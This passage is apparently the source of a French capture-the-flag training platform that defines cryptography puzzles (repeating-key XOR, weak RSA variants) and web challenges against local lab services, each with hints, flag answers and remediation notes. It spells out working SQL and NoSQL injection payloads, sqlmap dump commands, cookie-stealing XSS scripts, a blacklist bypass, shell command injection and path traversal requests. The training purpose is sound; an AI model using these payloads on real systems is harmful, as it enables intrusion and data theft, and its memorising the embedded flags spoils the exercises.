analyse de Kasiski pour trouver la longueur de clé, puis analyse de fréquences sur chaque
sous-colonne — hors scope ici, mais retiens le nom.)*

### Pourquoi c'est dangereux en vrai
Une clé **réutilisée** et plus courte que le message laisse filtrer des motifs statistiques :
c'est justement ce que l'analyse de Kasiski exploite. Une clé aussi longue que le message et
jamais réutilisée, elle, est prouvée incassable (c'est le **masque jetable** / One-Time Pad).

### Comment Chronos renforcerait ce carnet
- Ne jamais réutiliser une clé plus courte que le message pour un chiffrement par flux.
- Utiliser un algorithme moderne (AES-GCM, ChaCha20) qui ne laisse fuiter aucune statistique du texte clair.
""",
    },
    {
        "key": "cr_xor",
        "name": "La Clé Jumelle — XOR Empilé",
        "category": "6 — Le Trésor du Dragon (Cryptographie)",
        "value": 200,
        "difficulty": "Difficile",
        "description": f"""Le Dragon, convaincu que personne n'oserait fouiller son propre antre, chiffre ses
notes avec un XOR octet par octet contre une clé répétée, puis empile deux couches d'encodage
par-dessus avant de les ranger. Voici la note interceptée :

```
{CRYPTO['cr_xor_cipher_b64']}
```

*(Théorie du XOR à clé répétée et des encodages empilés : voir la page* **Les Cours** *, section 6.)*

**Outil conseillé :** [CyberChef](https://gchq.github.io/CyberChef/) — empile les recettes
**From Base64** puis **From Hex**, puis termine avec **XOR Brute Force** (clé courte) ou **XOR**
une fois la clé devinée par crib-dragging.
""",
        "hint": "Un flag commence toujours par `flag{`. Une fois les deux encodages retirés (dans quel ordre ont-ils été ajoutés ?), XOR ces 9 premiers octets avec `flag{` : ce que tu obtiens se répète — c'est la clé, et sa longueur te dit sur combien d'octets elle se répète.",
        "solution": f"""## La leçon : XOR à clé courte et répétée, c'est du Vigenère en binaire

`A XOR B XOR B = A` : si on connaît (ou devine) une partie du texte clair, XOR-er cette partie
avec le chiffré correspondant **révèle directement la clé** à cet endroit. Avec une clé répétée
sur tout le message, connaître un fragment de clair suffit à révéler toute une période de la clé,
puis à déchiffrer le reste.

### Comment tu l'as cassé
1. **Base64 → hexadécimal.** La donnée interceptée est du Base64 ; une fois décodée, on obtient
   une chaîne de caractères hexadécimaux (pas encore lisible).
2. **Hexadécimal → octets bruts.** Décoder cet hexadécimal donne les octets réels du résultat XOR.
3. **Crib-dragging.** Le texte clair commence par `flag{{` (convention du jeu) : XOR-er ces 9
   premiers octets avec `C`,`H`,`R`,`O`,`N`,`O`,`S`,`{{` donne la clé (`{CRYPTO['cr_xor_key']}`,
   7 octets — le nom du Dragon lui-même, une signature qu'il n'aurait jamais dû répéter), qui se
   répète ensuite proprement. XOR-er
   toute la suite avec cette clé répétée donne `flag{{{FLAGS['cr_xor']}}}`. CyberChef
   (*XOR Brute Force*) arrive au même résultat sans même connaître le clair, en testant toutes les
   clés courtes et en filtrant celles qui donnent du texte lisible.

### Pourquoi c'est dangereux en vrai
Une clé plus courte que le message qui se répète donne exactement la même faiblesse qu'un
Vigenère trop court : **texte clair connu (ou partiellement deviné) + clé courte = clé récupérée**.
Empiler des encodages (hex, Base64) n'ajoute aucune sécurité : ce sont de simples représentations
réversibles sans clé, à ne jamais confondre avec du chiffrement.

### Comment Chronos renforcerait cette note
- XOR n'est sûr que dans un cas précis : le **masque jetable**, une clé aussi longue que le
  message, aléatoire, et jamais réutilisée.
- Pour un usage normal, un chiffrement par bloc authentifié (AES-GCM) avec un nonce unique par message.
""",
    },
    {
        "key": "cr_rsa",
        "name": "Le Sceau du Dragon Naïf — RSA à Petit Module",
        "category": "6 — Le Trésor du Dragon (Cryptographie)",
        "value": 300,
        "difficulty": "Difficile",
        "description": f"""Le Dragon a chiffré le code d'accès de son trésor avec RSA — mais il a choisi un
module `n` beaucoup trop petit pour être sûr.

```
n = {CRYPTO['cr_rsa_n']}
e = {CRYPTO['cr_rsa_e']}
c = {CRYPTO['cr_rsa_c']}
```

Le code (un nombre) une fois déchiffré EST le flag : `flag{{nombre_déchiffré}}`.

*(Théorie RSA : voir la page* **Les Cours** *, section 6.)* Une fois `p` et `q` connus :
`φ(n) = (p-1)(q-1)`, `d = e⁻¹ mod φ(n)` (`pow(e, -1, phi)` en Python ≥ 3.8), puis
`m = c^d mod n`.

**Outil conseillé :** [FactorDB](https://factordb.com/) — colle `n` ; s'il est assez petit, le
site le factorise instantanément. Termine le calcul en Python ou avec l'opération **Modular
Exponentiation** de [CyberChef](https://gchq.github.io/CyberChef/).
""",
        "hint": "La sécurité de RSA dépend ENTIÈREMENT de la difficulté à factoriser n. Regarde combien de chiffres il fait — est-ce vraiment hors de portée d'un site public comme FactorDB ?",
        "solution": f"""## La leçon : RSA dépend ENTIÈREMENT de la difficulté de factoriser n

RSA génère sa clé privée à partir de deux grands nombres premiers `p` et `q`, et sa sécurité
repose uniquement sur le fait que factoriser `n = p × q` est, en pratique, infaisable — **si**
`p` et `q` sont assez grands (2048 bits ou plus de nos jours). Ici `n` ne fait que quelques
chiffres : un site public le factorise en une requête.

### Comment tu l'as cassé
1. FactorDB donne `n = p × q` → `p = {CRYPTO['cr_rsa_p']}`, `q = {CRYPTO['cr_rsa_q']}`.
2. `φ(n) = (p-1)(q-1)`.
3. `d = e⁻¹ mod φ(n)` (inverse modulaire — `pow(e, -1, phi)` en Python ≥ 3.8).
4. `message = pow(c, d, n)` → `{FLAGS['cr_rsa']}` → flag `flag{{{FLAGS['cr_rsa']}}}`.

### Pourquoi c'est dangereux en vrai
Un module RSA trop petit, ou mal généré (facteurs partagés entre deux clés, premiers trop
proches...) a cassé de vrais systèmes en production. La taille du module est le PREMIER
paramètre que vérifie un auditeur.

### Comment Chronos renforcerait ce parchemin
- Utiliser un module RSA d'au moins 2048 bits (3072+ recommandé aujourd'hui), généré par une
  bibliothèque cryptographique éprouvée — jamais à la main.
- Pour un usage courant, préférer des courbes elliptiques (Ed25519, X25519) : sécurité
  équivalente avec des clés bien plus courtes.
""",
    },
    {
        "key": "cr_rsa3",
        "name": "La Racine Cubique Interdite — RSA Petit Exposant (e=3)",
        "category": "6 — Le Trésor du Dragon (Cryptographie)",
        "value": 250,
        "difficulty": "Difficile",
        "description": f"""Un alchimiste presse pressé a choisi un exposant public minuscule — et n'a ajouté
aucun bourrage (padding) à son message avant de le chiffrer. Cette fois, factoriser `n` ne
servirait à rien : il est bien trop grand. Et pourtant...

```
n = {CRYPTO['cr_rsa3_n']}
e = {CRYPTO['cr_rsa3_e']}
c = {CRYPTO['cr_rsa3_c']}
```

*(Théorie du petit exposant RSA sans padding : voir la page* **Les Cours** *, section 6.)*

**Outil conseillé :** aucun service en ligne ne fait ce calcul pour toi — un script Python
suffit : recherche binaire sur les entiers, ou `sympy.integer_nthroot(c, e)` si `sympy` est
installé.
""",
        "hint": "Si `m` est assez court pour que `m^e` ne dépasse jamais `n`, alors `c` est exactement `m` élevé à la puissance `e` — sans aucun modulo réel. Quelle opération inverse à `x → x^e` existe pour les entiers ?",
        "solution": f"""## La leçon : petit exposant + pas de padding = racine e-ième suffit

RSA chiffre `c = m^e mod n`. Si `m` est court et `e` petit, `m^e` peut rester strictement
inférieur à `n` : le modulo ne fait alors rien, `c` est littéralement `m^e`. Calculer la racine
`e`-ième entière de `c` retrouve `m` directement — sans factoriser `n`, sans clé privée.

### Comment tu l'as cassé
1. Vérifier que `n` est bien trop grand pour factoriser dans un temps raisonnable (c'est
   voulu : ce n'est pas la voie d'attaque ici).
2. Calculer la racine cubique entière de `c` (recherche binaire en Python pur, ou
   `sympy.integer_nthroot(c, 3)` qui renvoie aussi un booléen confirmant l'exactitude).
3. Convertir l'entier `m` obtenu en octets (`m.to_bytes((m.bit_length()+7)//8, 'big')`) puis
   décoder en UTF-8 : c'est directement `flag{{{FLAGS['cr_rsa3']}}}`.

### Pourquoi c'est dangereux en vrai
Un RSA "manuel", sans padding, reste courant dans du code amateur ou des CTF — jamais en
production chez un éditeur sérieux, mais les mêmes développeurs sous-estiment souvent à quel
point l'absence de padding transforme un simple problème de calcul entier en faille complète.

### Comment Chronos renforcerait ce parchemin
- Toujours utiliser un schéma de padding standard (OAEP pour le chiffrement, PSS pour la
  signature) : le bourrage aléatoire garantit `m^e ≥ n` et élimine cette classe d'attaque.
- Préférer un exposant public standard (65537) à un petit exposant (3) par défense en
  profondeur, même si le vrai problème ici reste l'absence de padding.
""",
    },
    {
        "key": "cr_rsa_common",
        "name": "Les Modules Jumeaux — RSA Facteur Premier Partagé",
        "category": "6 — Le Trésor du Dragon (Cryptographie)",
        "value": 250,
        "difficulty": "Difficile",
        "description": f"""Deux clés publiques RSA distinctes, interceptées sur deux services différents —
mais générées par le même équipement, dont l'horloge de démarrage manque cruellement d'entropie.

```
n1 = {CRYPTO['cr_rsa_common_n1']}
n2 = {CRYPTO['cr_rsa_common_n2']}
e  = {CRYPTO['cr_rsa_common_e']}
c1 = {CRYPTO['cr_rsa_common_c1']}
```

(`c1` est le chiffré du message produit avec `n1`.)

*(Théorie du facteur premier partagé : voir la page* **Les Cours** *, section 6.)*

**À ne pas confondre.** Il existe une attaque différente, aussi appelée « module commun » dans
certains cours : le MÊME `n` réutilisé avec deux exposants publics différents pour chiffrer le
MÊME message. Ici, ce sont deux `n` **distincts** qui partagent un facteur premier — pas le même
`n` du tout.

**Outil conseillé :** aucun site web ne fait ça pour toi — Python et son module `math` suffisent
largement (`from math import gcd`).
""",
        "hint": "Un `pgcd` de deux grands nombres aléatoires normalement générés vaut presque toujours 1. S'il ne vaut PAS 1 ici, que peut valoir ce résultat, exactement ?",
        "solution": f"""## La leçon : un facteur premier partagé se retrouve sans factoriser quoi que ce soit

`gcd(n1, n2)` se calcule en quelques microsecondes, quelle que soit la taille des nombres
(algorithme d'Euclide). Si deux modules RSA générés indépendamment partagent malgré tout un
facteur premier, ce pgcd le révèle directement — aucune factorisation n'est nécessaire.

### Comment tu l'as cassé
1. `p = gcd(n1, n2)` (Python : `from math import gcd`).
2. `q1 = n1 // p`.
3. `φ(n1) = (p-1) * (q1-1)`.
4. `d1 = pow(e, -1, φ(n1))` (inverse modulaire).
5. `m = pow(c1, d1, n1)`, converti en octets puis en UTF-8 : `flag{{{FLAGS['cr_rsa_common']}}}`.

### Pourquoi c'est dangereux en vrai
Des recherches académiques ont scanné des millions de clés RSA publiques sur Internet avec un
« batch GCD » et en ont trouvé des milliers partageant un facteur premier — souvent des
équipements réseau embarqués ayant généré leur clé juste après le démarrage, avant d'avoir
accumulé assez d'entropie matérielle. Chaque clé prise isolément semblait pourtant parfaitement
solide.

### Comment Chronos renforcerait ces deux parchemins
- Chaque clé RSA doit être générée avec des nombres premiers **indépendants et imprévisibles**,
  issus d'un générateur cryptographiquement sûr disposant de suffisamment d'entropie.
- Auditer régulièrement un parc de clés publiques avec un outil de « batch GCD » permet de
  détecter ce type de réutilisation à grande échelle avant qu'un attaquant ne le fasse.
""",
    },
]


# ---------------------------------------------------------------------------
# Potion de bienvenue — quête tutoriel, gratuite, qui offre les premiers points
# de "mana" pour pouvoir s'offrir une potion d'indice ailleurs sans être bloqué
# à 0 point (CTFd refuse de débloquer un indice si le score est insuffisant).
# ---------------------------------------------------------------------------
ONBOARDING_CHALLENGES = [
    {
        "key": "welcome",
        "name": "Le Premier Pas — Bienvenue dans Elyndor",
        "category": "0 — Le Sanctuaire de Chronos (Bienvenue)",
        "value": 20,
        "difficulty": "Tutoriel",
        "description": f"""Bienvenue, aventurier·ère. CHRONOS — *Cyber Hacking Range : Opérations Numériques,
Offensive & Simulation* — est le nom du sanctuaire hors du temps d'où le Titan Chronos observe
Elyndor, un royaume fracturé entre sept peuples : elfes, nains, trolls, orcs, humains, sorciers,
et un Dragon tapi sur son trésor. Un même mal — des sceaux de magie brisée, laissés par négligence
plutôt que par malice — ronge chacun de leurs territoires. Chaque salle que tu visiteras en cache
un ; le briser révèle un flag et, juste après, le grimoire de la salle t'explique **comment** et
**pourquoi** ça a marché.

**Trois règles avant de franchir le premier sceau :**

1. **Format du flag.** Tout flag ressemble à `flag{{quelque_chose}}`. Seule la partie **entre
   les accolades** compte vraiment : tu peux soumettre `flag{{quelque_chose}}` ou juste
   `quelque_chose`, les deux sont acceptés.
2. **Les indices sont des potions, pas de l'eau.** Boire une potion d'indice (bouton *Indice*)
   **coûte des points**, déduits immédiatement de ton score. Garde-les pour quand tu sèches
   vraiment.
3. **Le grimoire s'ouvre après la victoire.** L'onglet *Explication* d'un challenge reste
   verrouillé jusqu'à ce que tu soumettes le bon flag — pas avant, pour ne rien spoiler.

Cette première quête est offerte : elle te donne {20} points de mana de départ, pour que tu
puisses t'offrir une potion d'indice ailleurs sans repartir de zéro. Le flag est juste là, à
portée de main : `flag{{premi3r_p4s_d4ns_elyndor}}`.""",
        "hint": "Il est écrit en toutes lettres dans l'énoncé. Relis-le.",
        "solution": """## Bienvenue dans Elyndor

Tu viens de gagner ton premier flag — et surtout, les premiers points de mana qui te permettront
de t'offrir une potion d'indice ailleurs sans être bloqué (un compte à 0 point ne peut rien
acheter : c'est voulu, mais Chronos t'offre une réserve de départ).

### Comment naviguer dans Elyndor
- **0 — Le Sanctuaire de Chronos** : ce tutoriel.
- **1 à 5** : les royaumes d'Elyndor (forêt des elfes, forges naines, ponts du troll, camp des
  orcs, archives humaines) — chacun a une cible web réelle à attaquer sur `http://127.0.0.1:5000`,
  et chaque flag y est caché derrière une couche de Base64.
- **6 — Le Trésor du Dragon** : cryptographie, surtout hors ligne (César, Vigenère, XOR, hash,
  RSA, Base64) ; deux quêtes (hash tronqué, extension de longueur) ont leur propre petit
  serveur-oracle, comme les quêtes portées.
- **7 — Les Voies du Sorcier** : SSRF, portées du Grimoire de Polygone.
- Page **Les Cours** (barre de navigation) : la théorie de chaque royaume, en détail.

Bonne chasse.
""",
    },
]



# ---------------------------------------------------------------------------
# Quêtes portées du dépôt privé "ctf-learn-attack" (alias Polygone), adaptées
# pour tourner sans Docker (voir PORTAGE.md pour le détail de chaque adaptation
# : bac à sable pour les LFI, shell simulé pour l'injection de commande, en-tête
# secret à la place de l'isolation réseau pour les SSRF, Mongo émulé en mémoire).
# Format : la quête complète (résumé, sous-types, technique, commandes) est
# visible AVANT résolution dans la description — "defense" est le COURT rappel
# de correction qui, lui, ne s'affiche qu'après le bon flag.
# ---------------------------------------------------------------------------
WEB2_CHALLENGES = [
    {
        "key": "p_sqli",
        "name": "Le Marché Orc Bavard — Injection SQL (In-Band)",
        "category": "4 — Le Camp des Orcs (Injection)",
        "value": 100,
        "difficulty": "Normal",
        "base_url": "http://127.0.0.1:5001",
        "description": """Le marché du camp orc construit ses requêtes SQL par simple concaténation de texte, et affiche
directement les erreurs SQL. Le formulaire de connexion (`/`) ET la recherche de produits
(`/products?search=`) sont vulnérables.

*(Théorie de l'injection SQL : voir la page* **Les Cours** *, section 4.)*

**Sous-types** (chacun a sa propre quête dédiée avec SON flag) : **in-band** (ce challenge,
error/UNION-based, résultat visible directement) · **blind booléen** → "Le Chaman
Silencieux" · **blind temporel** → "Le Sablier du Chaman" · **NoSQL (MongoDB)** → "Le
Rituel Sans Loi".

**1. Auth bypass direct**, champ `username` :
```
admin' --
' OR '1'='1' --
```
```bash
curl -s -X POST http://127.0.0.1:5001/ -d "username=admin' --" -d "password=x"
```

**2. UNION-based** sur `/products?search=` — d'abord le nombre de colonnes (`ORDER BY`), puis :
```
' UNION SELECT 1,2,3,4-- -
' UNION SELECT label,value,3,4 FROM secrets-- -
```

**3. Automatiser avec sqlmap :**
```bash
sqlmap -u "http://127.0.0.1:5001/products?search=test" --batch -D main -T secrets --dump
```

Objectif : récupérer le flag (table `secrets`, ou en te connectant en admin).""",
        "hint": "Une apostrophe dans `username` ferme la chaîne SQL. `--` commente la suite de la requête (le contrôle du mot de passe).",
        "defense": """**Requêtes paramétrées**, jamais de concaténation :
```python
cur.execute("SELECT * FROM users WHERE username = ?", (username,))
```
Un ORM (SQLAlchemy, Django ORM) élimine la classe de bug si on évite `.raw()`/`text()` concaténé.
Moindre privilège sur le compte SQL applicatif. Un WAF aide en profondeur, n'est jamais LA correction.""",
    },
    {
        "key": "p_sqli_bb",
        "name": "Le Chaman Silencieux — Injection SQL (Blind Booléenne)",
        "category": "4 — Le Camp des Orcs (Injection)",
        "value": 150,
        "difficulty": "Normal",
        "base_url": "http://127.0.0.1:5009",
        "description": """`?sku=` ne renvoie jamais d'erreur ni de contenu réfléchi : seulement "Disponible" ou
"Indisponible". C'est un **oracle booléen** pur.

*(Théorie de l'injection SQL blind booléenne : voir la page* **Les Cours** *, section 4.)*

**Pourquoi pas de l'in-band ici ?** Masquer les messages d'erreur SQL ne corrige RIEN tant que la
requête reste construite par concaténation — l'injection fonctionne toujours, juste plus lente.

**1. Confirmer l'injection** (`A100` est connu et disponible) :
```bash
curl -s --get http://127.0.0.1:5009/ --data-urlencode "sku=A100' AND '1'='1" | grep -o "Disponible\\|Indisponible"
curl -s --get http://127.0.0.1:5009/ --data-urlencode "sku=A100' AND '1'='2" | grep -o "Disponible\\|Indisponible"
```

**2. Extraire un caractère** avec `substr()` :
```bash
curl -s --get http://127.0.0.1:5009/ --data-urlencode "sku=A100' AND substr((SELECT value FROM secrets WHERE id=1),1,1)='C"
```

**3. Automatiser** (script Python caractère par caractère) ou `sqlmap --technique=B --dump`.""",
        "hint": "`A100' AND '1'='1` doit rester Disponible, `A100' AND '1'='2` doit devenir Indisponible : c'est ta confirmation. Ensuite boucle sur `substr(...)='X'` pour chaque position.",
        "defense": """**Requêtes paramétrées**, toujours :
```python
db.execute("SELECT available FROM stock WHERE sku = ? LIMIT 1", (sku,))
```
Masquer les erreurs SQL n'est **pas une protection**, juste un ralentissement. Un WAF détecte des
patterns de blind SQLi évidents, en couche supplémentaire seulement.""",
    },
    {
        "key": "p_sqli_bt",
        "name": "Le Sablier du Chaman — Injection SQL (Blind Temporelle)",
        "category": "4 — Le Camp des Orcs (Injection)",
        "value": 200,
        "difficulty": "Normal",
        "base_url": "http://127.0.0.1:5010",
        "description": """`?code=` renvoie TOUJOURS exactement la même réponse, quel que soit le résultat de la
requête SQL exécutée derrière. Seul le **délai de réponse** fuit de l'information.

*(Théorie de l'injection SQL blind temporelle : voir la page* **Les Cours** *, section 4.)*

> Note : la base est SQLite (pas de `SLEEP()` natif), mais une fonction `SLEEP(n)` a été
> enregistrée manuellement pour pratiquer exactement la syntaxe MySQL (`AND SLEEP(5)`). Délais
> plafonnés à 8 secondes par requête.

**1. Confirmer le délai :**
```bash
time curl -s --get http://127.0.0.1:5010/ --data-urlencode "code=x' OR SLEEP(3)-- " -o /dev/null
```

**2. Extraire un bit conditionnel** avec `CASE WHEN` :
```bash
time curl -s --get http://127.0.0.1:5010/ \\
  --data-urlencode "code=x' OR (SELECT CASE WHEN substr((SELECT value FROM secrets WHERE id=1),1,1)='C' THEN SLEEP(2) ELSE 0 END)-- "
```

**3. Automatiser** (script Python avec mesure de délai) ou `sqlmap --technique=T --time-sec=2`.""",
        "hint": "`SLEEP(3)` doit ajouter ~3 secondes mesurables (`time curl ...`). Puis remplace la condition fixe par un `CASE WHEN substr(...)=X THEN SLEEP(2) ELSE 0 END` pour chaque caractère à deviner.",
        "defense": """**Requêtes paramétrées**, sans exception. Masquer le résultat (comme ici) ne protège de
rien : le TEMPS d'exécution reste une fuite tant que la requête est injectable. Des délais
anormaux et répétés depuis la même IP sont un signal de détection fiable côté monitoring.""",
    },
    {
        "key": "p_sqli_nosql",
        "name": "Le Rituel Sans Loi — Injection NoSQL",
        "category": "4 — Le Camp des Orcs (Injection)",
        "value": 150,
        "difficulty": "Normal",
        "base_url": "http://127.0.0.1:5011",
        "description": """API JSON pure (MongoDB émulé). `POST /api/login` avec `{"username","password"}` — le
type des valeurs reçues n'est jamais vérifié.

*(Théorie de l'injection NoSQL : voir la page* **Les Cours** *, section 4.)*

**1. Authentification normale :**
```bash
curl -s -X POST http://127.0.0.1:5011/api/login -H "Content-Type: application/json" \\
  -d '{"username": "alice", "password": "alicepass123"}'
```

**2. L'injection — remplacer la valeur par un objet :**
```bash
curl -s -X POST http://127.0.0.1:5011/api/login -H "Content-Type: application/json" \\
  -d '{"username": "admin", "password": {"$ne": null}}'
```
`{"$ne": null}` se lit "différent de null" — toujours vrai pour un mot de passe non vide.
D'autres opérateurs marchent aussi : `{"$gt": ""}`, `{"$exists": true}`.

**3. Utiliser le token** reçu sur `/api/admin` avec `Authorization: Bearer <token>` pour lire le flag.""",
        "hint": "Remplace la valeur du champ `password` par un objet JSON (`{\"$ne\": null}`) au lieu d'une chaîne de caractères — le serveur ne vérifie jamais que c'est bien du texte.",
        "defense": """Ne **jamais** faire confiance au type d'une valeur client : forcer `isinstance(x, str)`
ou valider le schéma JSON (Pydantic/Marshmallow) avant toute requête. Hasher les mots de passe
(bcrypt/argon2) : même avec `$ne`, un hash ne se contourne pas aussi facilement.""",
    },
    {
        "key": "p_xss",
        "name": "Le Trophée Partagé — Cross-Site Scripting (XSS Stockée)",
        "category": "4 — Le Camp des Orcs (Injection)",
        "value": 150,
        "difficulty": "Normal",
        "base_url": "http://127.0.0.1:5002",
        "description": """SecurePaste, le tableau de trophées du camp : `/paste/<id>` affiche le contenu SANS
échappement (stocké), `/search?q=` réfléchit `q` sans échappement. Le "chef de guerre" relit les
trophées signalés avec un cookie de session contenant le flag (cookie non `HttpOnly`).

> Adaptation CHRONOS (pas de Docker/Playwright) : le bot du chef de guerre est simulé côté serveur — quand
> un paste est **signalé**, le service vérifie lui-même si son contenu contiendrait un script
> exécutable dans un vrai navigateur, et si oui, simule le vol de cookie vers `/collect`. C'est
> exactement ce qu'un vrai navigateur ferait, juste sans en lancer un réellement.

*(Théorie du XSS et de ses sous-types : voir la page* **Les Cours** *, section 4.)*

**1. Créer un paste piégé et le signaler :**
```bash
curl -s http://127.0.0.1:5002/paste -d "title=test" \\
  -d "content=<script>fetch('/collect?c='+encodeURIComponent(document.cookie))</script>"
curl -s http://127.0.0.1:5002/report -d "paste_id=<ID_DU_PASTE>"
```

**2. Récupérer le flag :**
```bash
curl -s http://127.0.0.1:5002/leaks
```""",
        "hint": "Un `<script>fetch('/collect?c='+document.cookie)</script>` stocké, une fois signalé (`/report`), est rejoué par le chef de guerre : le flag apparaît sur `/leaks`.",
        "defense": """Échapper systématiquement à l'affichage (Jinja2 échappe par défaut, ne jamais utiliser
`| safe` sur une entrée utilisateur). `Content-Security-Policy` restrictive (`script-src
'self'`). Cookies de session en `HttpOnly` (inaccessibles à `document.cookie`) + `SameSite`.""",
    },
    {
        "key": "p_xss_easy",
        "name": "Le Totem d'Annonces — XSS Réfléchie (Facile)",
        "category": "4 — Le Camp des Orcs (Injection)",
        "value": 75,
        "difficulty": "Facile",
        "base_url": "http://127.0.0.1:5014",
        "description": """`?msg=` est réinjecté tel quel dans la page, sans AUCUN échappement. Pas de bot ici : le
but est de prouver qu'on peut faire exécuter du HTML/JS arbitraire au navigateur qui ouvre le lien.

Le serveur fait l'équivalent de `"<p>Résultat : " + msg + "</p>"` : tout ce que tu mets dans
`msg` devient du HTML littéral dans la page.

**1. Casser le contexte HTML :**
```bash
curl -s "http://127.0.0.1:5014/?msg=<b>test</b>"
```

**2. Injecter du JavaScript :**
```
http://127.0.0.1:5014/?msg=<script>alert(document.domain)</script>
```

**3. Sans le mot "script"** (si un jour filtré) :
```
<img src=x onerror=alert(1)>
<svg onload=alert(1)>
```

Le serveur détecte lui-même un payload qui casserait le contexte HTML (balise `<script>` ou
gestionnaire `on*=`) et révèle le flag — exactement ce qu'un vrai navigateur exécuterait.""",
        "hint": "`?msg=<script>alert(1)</script>` (ou `<img src=x onerror=alert(1)>`) suffit — rien n'est échappé.",
        "defense": """Échapper systématiquement toute donnée utilisateur avant insertion HTML — Jinja2
`render_template()` échappe par défaut, jamais de concaténation brute. `Content-Security-Policy`
et cookies `HttpOnly` en filet de sécurité supplémentaire.""",
    },
    {
        "key": "p_xss_hard",
        "name": "Le Conseil de Guerre Scellé — XSS Stockée + CSP (Difficile)",
        "category": "4 — Le Camp des Orcs (Injection)",
        "value": 300,
        "difficulty": "Difficile",
        "base_url": "http://127.0.0.1:5015",
        "description": """Dépose une motion devant le conseil de guerre : une liste noire filtre `<script`,
`onerror`, `onload`, `javascript:`, et une CSP est présente. Le bot du "chef de guerre" (simulé,
voir quête "Le Trophée Partagé") relit les motions transmises.

**Deux défenses, deux angles morts.** (1) Une liste noire ne peut qu'énumérer ce à quoi on a
pensé — elle oublie `onfocus` et une vingtaine d'autres gestionnaires d'événements. (2) La CSP
contient `script-src 'self' 'unsafe-inline'` : `'unsafe-inline'` annule toute protection contre
le JS inline. **La présence d'une protection ne dit rien de son efficacité réelle.**

**1. Vérifier ce que la CSP autorise vraiment :**
```bash
curl -sI http://127.0.0.1:5015/ | grep -i content-security-policy
```

**2. Contourner la liste noire.** Elle bloque `<script`, `onerror`, `onload`, `javascript:` —
mais le HTML connaît des dizaines d'autres gestionnaires d'événements (`on*=`) qui exécutent
aussi du JavaScript, sans jamais utiliser le mot `script`. Il t'en faut un qui se déclenche
**sans aucune interaction de l'utilisateur** (ici, du bot) — pas un clic, pas un survol.

**3. Transmettre au Conseil et récupérer le flag :**
```bash
curl -s -X POST http://127.0.0.1:5015/submit -d "petition_id=<ID>"
curl -s http://127.0.0.1:5015/leaks
```""",
        "hint": "`onerror`/`onload`/`<script`/`javascript:` sont bloqués. Quel attribut HTML force un champ à prendre le focus DÈS le chargement de la page, sans aucun clic — et quel gestionnaire d'événement se déclenche quand un champ prend le focus ?",
        "defense": """### Comment le sceau se brise
```bash
curl -s -X POST http://127.0.0.1:5015/petition \\
  --data-urlencode "title=Petition legitime" \\
  --data-urlencode 'content=<input autofocus onfocus="fetch(`/collect?c=`+document.cookie)">'
```
`autofocus` déclenche le focus dès le chargement — sans clic — et `onfocus` s'exécute alors,
sans jamais écrire `<script`, `onerror`, `onload` ni `javascript:`.

### La correction
**Jamais de liste noire** pour une sanitization HTML — liste **blanche** de balises/
attributs (`bleach` en Python). **CSP stricte sans `'unsafe-inline'`**, avec un nonce aléatoire
par requête pour les scripts légitimes. Auditer sa CSP (CSP Evaluator), ne jamais supposer.""",
    },
    {
        "key": "p_cmdi",
        "name": "Le Coursier aux Ordres — Injection de Commande",
        "category": "4 — Le Camp des Orcs (Injection)",
        "value": 150,
        "difficulty": "Normal",
        "base_url": "http://127.0.0.1:5003",
        "description": """Le champ `host` est passé à `ping -c 1 <host>` dans un shell système.

> Adaptation CHRONOS : comme pour la quête "Le Cri de Guerre Orc" (intranet d'Elyndor), le
> shell est **simulé** — aucune commande n'est réellement exécutée sur ta machine, pour pouvoir
> lancer ce poste nativement, sans conteneur, sans risque. Le comportement observable (quels
> séparateurs marchent, ce que `cat /flag.txt` renvoie) est fidèle à un vrai shell Linux.

*(Théorie de l'injection de commande : voir la page* **Les Cours** *, section 4.)* Les
séparateurs de commandes shell (`;`, `&&`, `||`, `` ` ``, `$()`) permettent d'en exécuter une 2e.

**1. Séparateurs à tester :**
```
127.0.0.1; whoami
127.0.0.1 && whoami
127.0.0.1 || whoami
```

**2. Lire le flag :**
```bash
curl -s http://127.0.0.1:5003/ -X POST --data-urlencode "host=127.0.0.1; cat /flag.txt"
```

**3. Blind** (si la sortie n'était pas affichée) : `127.0.0.1; sleep 5` + mesurer le délai.""",
        "hint": "`;` enchaîne deux commandes dans un shell, quoi qu'il arrive à la première. Essaie `127.0.0.1; ls` puis `127.0.0.1; cat /flag.txt`.",
        "defense": """Ne jamais passer d'entrée utilisateur à un shell — `subprocess.run(["ping","-c","1",host],
shell=False)`. Une liste d'arguments empêche tout caractère spécial shell d'être réinterprété.
Valider en plus avec une liste blanche stricte (regex IP/hostname), en défense en profondeur.""",
    },
    {
        "key": "p_lfi",
        "name": "La Bibliothèque Interdite — LFI / Path Traversal",
        "category": "5 — L'Archive des Humains (Fichiers)",
        "value": 100,
        "difficulty": "Normal",
        "base_url": "http://127.0.0.1:5004",
        "description": """Portail de documentation : `?page=nom.txt` est lu directement sur le disque, sans
validation.

> Adaptation CHRONOS : le "disque" de cette quête est un petit système de fichiers **simulé en
> mémoire** (sûr à lancer nativement, sans conteneur) — la logique de résolution de chemin
> (`os.path.join` + `../`) est strictement identique à celle d'un vrai disque.

*(Théorie du path traversal : voir la page* **Les Cours** *, section 5.)*

**1. Confirmer :**
```bash
curl -s "http://127.0.0.1:5004/?page=../app.py"
```

**2. Remonter vers le dossier secret.** `robots.txt` liste toujours un bon point de départ de
reconnaissance — regarde-le avant de deviner à l'aveugle :
```bash
curl -s http://127.0.0.1:5004/robots.txt
```
Une fois le dossier repéré, combine `../` avec son nom et celui du fichier recherché
(`flag.txt`).

Si un filtre bloquait `../` littéral (pas le cas ici) : encodage URL (`..%2f`), doublement de
points et barres (`....//`), autre encodage (`%2e%2e%2f`).""",
        "hint": "`robots.txt` révèle le nom du dossier secret, frère de `pages/` — un seul `../` les sépare. Combine-le avec `flag.txt`.",
        "defense": """### Comment le sceau se brise
```bash
curl -s "http://127.0.0.1:5004/?page=../secret/flag.txt"
```
`secret/flag.txt` est un seul `../` au-dessus de `pages/` — la position exacte que révélait
`robots.txt`.

### La correction
Ne jamais construire un chemin fichier depuis une entrée brute. Normaliser
(`os.path.realpath`) PUIS vérifier que le résultat reste sous le dossier autorisé — jamais l'inverse.
Préférer une liste blanche de noms de fichiers (un `dict` id → chemin fixe) à un filtrage de `../`.""",
    },
    {
        "key": "p_lfi_easy",
        "name": "Le Scribe Négligent — LFI (Facile)",
        "category": "5 — L'Archive des Humains (Fichiers)",
        "value": 75,
        "difficulty": "Facile",
        "base_url": "http://127.0.0.1:5016",
        "description": """Pas besoin de `../` sur ce poste — vraiment.

> Adaptation CHRONOS : système de fichiers simulé en mémoire (voir "La Bibliothèque
> Interdite"), même logique `os.path.join` que sur un vrai disque.

